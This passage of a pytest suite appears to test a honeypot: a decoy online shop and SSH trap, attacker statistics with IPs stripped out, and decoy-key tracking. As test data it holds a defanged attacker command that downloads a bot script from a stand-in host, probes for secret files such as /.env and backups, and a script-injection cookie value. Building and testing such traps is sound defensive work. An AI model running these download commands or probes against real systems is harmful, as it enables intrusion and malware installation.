    assert stats["ssh"]["connections"] == 4 and stats["ssh"]["login_attempts"] == 1
    text = json.dumps(stats)
    assert pw not in text and "198.51.100." not in text
    assert stats["ssh"]["top_commands"][0]["label"] == "wget hxxp://198[.]51[.]100[.]7/bot.sh"


# ---------------------------------------------------------------- campaigns, reputation, weekly report
def test_campaigns_group_ips_running_the_same_script(env, monkeypatch):
    client, ext, cfg, events = env
    for i in range(4):  # one "botnet": same paths in the same order, from 4 IPs
        for p in ("/wp-login.php", "/.env", "/wp-config.php.bak"):
            client.get(p, environ_base={"REMOTE_ADDR": f"198.51.100.{i}"})
    client.get("/readme.html", environ_base={"REMOTE_ADDR": "203.0.113.77"})
    from stats import build_stats
    monkeypatch.delenv("HT_ABUSEIPDB_KEY", raising=False)
    args = type("A", (), {"events": [cfg.event_log], "state": cfg.state_db, "mail_dir": None, "geoip_city": None,
                          "geoip_asn": None, "launch_at": None})
    stats = build_stats.build(args, cfg)
    camp = stats["campaigns"]
    assert len(camp) == 1 and camp[0]["ips"] == 4 and camp[0]["label"].startswith("/wp-login.php → /.env")
    assert "198.51.100" not in json.dumps(stats)


def test_reputation_lookups_are_capped_cached_and_aggregated(tmp_path):
    from stats.reputation import Reputation, summarize
    calls = []

    def fake(ip):
        calls.append(ip)
        return {"abuseConfidenceScore": 100 if ip.endswith(".1") else 0, "totalReports": 5 if ip.endswith(".1") else 0,
                "usageType": "Data Center/Web Hosting/Transit", "isTor": False, "ipAddress": ip, "domain": "x"}
    rep = Reputation(str(tmp_path / "r.sqlite3"), "k", max_new_per_run=2, fetch=fake)
    ips = ["192.0.2.1", "192.0.2.2", "192.0.2.3"]
    assert len(rep.lookup_many(ips)) == 2 and len(calls) == 2, "capped per run"
    known = rep.lookup_many(ips)
    assert len(known) == 3 and len(calls) == 3, "cached ones are not fetched again"
    s = summarize(known)
    assert s["checked"] == 3 and s["pct_already_reported"] == 33.3
    assert "192.0.2" not in json.dumps(s) and "domain" not in json.dumps(known)


def test_weekly_report_has_no_ips():
    from stats.weekly_report import build_report
    demo = json.load(open(os.path.join(ROOT, "dashboard", "demo-stats.json")))
    body = build_report(demo)
    assert "Honeytrail weekly report" in body and "SSH:" in body
    assert not re.search(r"\b\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}\b", body)


def test_sigma_rules_parse():
    sigma = pytest.importorskip("sigma.collection")
    rules = sigma.SigmaCollection.load_ruleset([os.path.join(ROOT, "detections", "sigma")]).rules
    assert len(rules) >= 6 and not any(r.errors for r in rules)


def test_owner_visits_are_left_out(env, monkeypatch):
    client, ext, cfg, events = env
    client.get("/", environ_base={"REMOTE_ADDR": "192.0.2.10"})
    client.get("/", environ_base={"REMOTE_ADDR": "203.0.113.200"})
    from stats import build_stats
    monkeypatch.setenv("HT_IGNORE_IPS", "192.0.2.0/24, 198.51.100.1")
    args = type("A", (), {"events": [cfg.event_log], "state": cfg.state_db, "mail_dir": None, "geoip_city": None,
                          "geoip_asn": None, "launch_at": None})
    assert build_stats.build(args, cfg)["totals"]["unique_ips"] == 1


def test_ssh_and_email_hits_alert_once(tmp_path):
    from stats.build_stats import alert_new_hits
    sent = []
    stats = {"trackers": {"recent": [
        {"ts": "t1", "tracker": "planted_secret_reused_ssh", "confidence": "high", "source": "ssh"},
        {"ts": "t2", "tracker": "canary_password_on_ssh", "confidence": "low", "source": "ssh"},
        {"ts": "t3", "tracker": "planted_secret_reused", "confidence": "high", "source": "wp-login"}]}}
    p = str(tmp_path / "seen.json")
    assert alert_new_hits(stats, p, sent.append) == 1
    assert alert_new_hits(stats, p, sent.append) == 0 and len(sent) == 1


def test_decoy_key_use_reaches_stats_and_traces_same_ip(env, tmp_path):
    client, ext, cfg, events = env
    cfg.canary_webhook_token = "hook"
    client.get("/.env", environ_base={"REMOTE_ADDR": "203.0.113.7"})
    n = len(events("http_request"))
    url = "/wp-json/cw-hooks/v1/hook"
    assert client.post(url, json={"memo": "Congrats! The newly saved webhook works", "src_ip": "127.0.0.1"}).status_code == 200
    assert not events("tracker_hit"), "the test ping is not a hit"
    for ip in ("203.0.113.7", "203.0.113.7", "198.51.100.3"):
        client.post(url, json={"memo": "x", "src_ip": ip}, environ_base={"REMOTE_ADDR": "192.0.2.1"})
    assert len(events("http_request")) == n, "webhook calls are not visitors"
    assert client.post("/wp-json/cw-hooks/v1/wrong", json={}).status_code == 404
    from stats import build_stats
    args = type("A", (), {"events": [cfg.event_log], "state": cfg.state_db, "mail_dir": None, "geoip_city": None,
                          "geoip_asn": None, "launch_at": None})
    s = build_stats.build(args, cfg)
    rows = s["trackers"]["recent"]
    assert len(rows) == 2 and s["totals"]["decoy_key_uses"] == 3
    assert [r["issued_path"] for r in rows if "issued_path" in r] == ["/.env"]
    assert "203.0.113." not in json.dumps(s)


# ---------------------------------------------------------------- storefront
def test_cart_works_and_never_trusts_the_visitor(env):
    client, *_ = env
    assert b"has been added to your cart" in client.get("/?add-to-cart=101").data
    client.get("/product/wax-melts-sampler/?add-to-cart=106&quantity=3")
    page = client.get("/cart/").data.decode()
    assert "$58.00" in page and "Cart (4)" in page          # 22 + 3 x 12
    page = client.get("/cart/?qty_101=2&qty_106=0&update_cart=1").data.decode()
    assert "$44.00" in page and "Wax melts" not in page
    assert "currently empty" in client.get("/cart/?remove_item=101").data.decode()
    for bad in ("101:99999999", "999:1", "101:-5", "<script>:1", "101:\u00b2", "," * 5000):
        client.set_cookie("woocommerce_cart_items", bad)
        r = client.get("/cart/?qty_101=abc&add-to-cart=%C2%B2")
        assert r.status_code == 200 and b"<script>:" not in r.data


def test_shop_never_asks_for_personal_details(env):
    client, *_ = env
    client.get("/?add-to-cart=101")
    page = client.get("/checkout/").data.decode()
    assert "temporarily unavailable" in page and "<form" not in page and "<input" not in page
    for p in ("/", "/shop/", "/cart/", "/product/cedar-smoke/"):
        body = client.get(p).data.decode()
        assert not re.search(r'type="(text|email|tel|password)"', body), p
    assert client.get("/product/3/").headers["Location"].endswith("/product/cinnamon-orchard/")
    assert client.get("/product/nope/").status_code == 404


def test_plain_words_for_what_visitors_wanted():
    from stats.intent import ACTION_GOAL, wanted
    for path, label in {"/": "Looking at the shop", "/.env": "Passwords and secret files", "/wp-config.php.bak": "Passwords and secret files",
                        "/backup.sql": "Customer files and backups", "/exports/customers.csv": "Customer files and backups",
                        "/wp-login.php": "Ways to log in", "/wp-content/themes/storefront/style.css": "Looking at the shop",
                        "/wp-content/plugins/woocommerce/assets/js/frontend/woocommerce.min.js": "Looking at the shop",
                        "/zzz": "Other pages and probes"}.items():
        assert wanted(path, []) == label, path
    assert wanted("/x", ["T1190"]) == "Known security holes"
    assert ACTION_GOAL["ListVerifiedEmailAddresses"] == "Send email or texts"


def test_stolen_data_is_totalled_by_country():
    from stats.build_stats import tracker_countries
    rows = [{"seen_from": "France", "uses": 21}, {"seen_from": "France", "uses": 5}, {"seen_from": "Brazil"}, {"tracker": "email"}]
    assert tracker_countries(rows) == [{"label": "France", "n": 26, "hits": 2}, {"label": "Brazil", "n": 1, "hits": 1}]


def test_ssh_program_names_follow_the_privacy_rules():
    from stats.build_stats import Geo, SSHStats, defang
    ssh, geo = SSHStats(), Geo(None, None)
    def seen(version, *ips):
        for ip in ips:
            ssh.add({"event": "ssh_client", "version": version}, ip, None, geo)
    seen("SSH-2.0-Go", "203.0.113.1", "203.0.113.2", "203.0.113.3")
    seen("SSH-2.0-rare-tool", "203.0.113.1", "203.0.113.1", "203.0.113.2")
    seen("MGLNDD_192.0.2.44_22", "203.0.113.1", "203.0.113.2", "203.0.113.3")
    out = ssh.summary()["clients"]
    assert [c["label"] for c in out] == ["SSH-2.0-Go", "MGLNDD_<ip>_22"]
    assert "192.0.2" not in json.dumps(out) and all(c["ips"] >= 3 for c in out)
    assert defang("x_192.0.2.44_22") == "x_192.0.2[.]44_22"


def test_dashboard_ids_used_by_the_script_exist():
    html = open("dashboard/index.html", encoding="utf-8").read()
    js = open("dashboard/app.js", encoding="utf-8").read()
    used = set(re.findall(r'(?:getElementById|ready|addCharts)\("([\w-]+)"', js))
    assert used and not {i for i in used if f'id="{i}"' not in html}
    assert "style=" not in html and "onclick" not in html, "the page's security policy blocks inline code"
